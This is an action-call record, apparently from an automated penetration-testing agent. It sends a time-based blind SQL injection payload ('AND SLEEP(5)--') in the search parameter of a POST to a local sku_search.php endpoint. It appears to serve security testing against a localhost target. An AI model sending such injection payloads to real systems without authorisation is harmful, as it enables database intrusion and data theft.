# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~8s, test time-based SQL injection on sku_search.php search parameter","directly_call_identifier":"test_sku_search_sqli_blind_time","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"method":"POST","post-params":"search=test%27%20AND%20SLEEP%285%29--","show-request":"yes","timeout":10,"url":"http://127.0.0.1:8081/sku_search.php"},"identifier":"test_sku_search_sqli_blind_time","next_movements":[{"id":"test_sku_search_sqli_blind","op":"doing"}]}
```

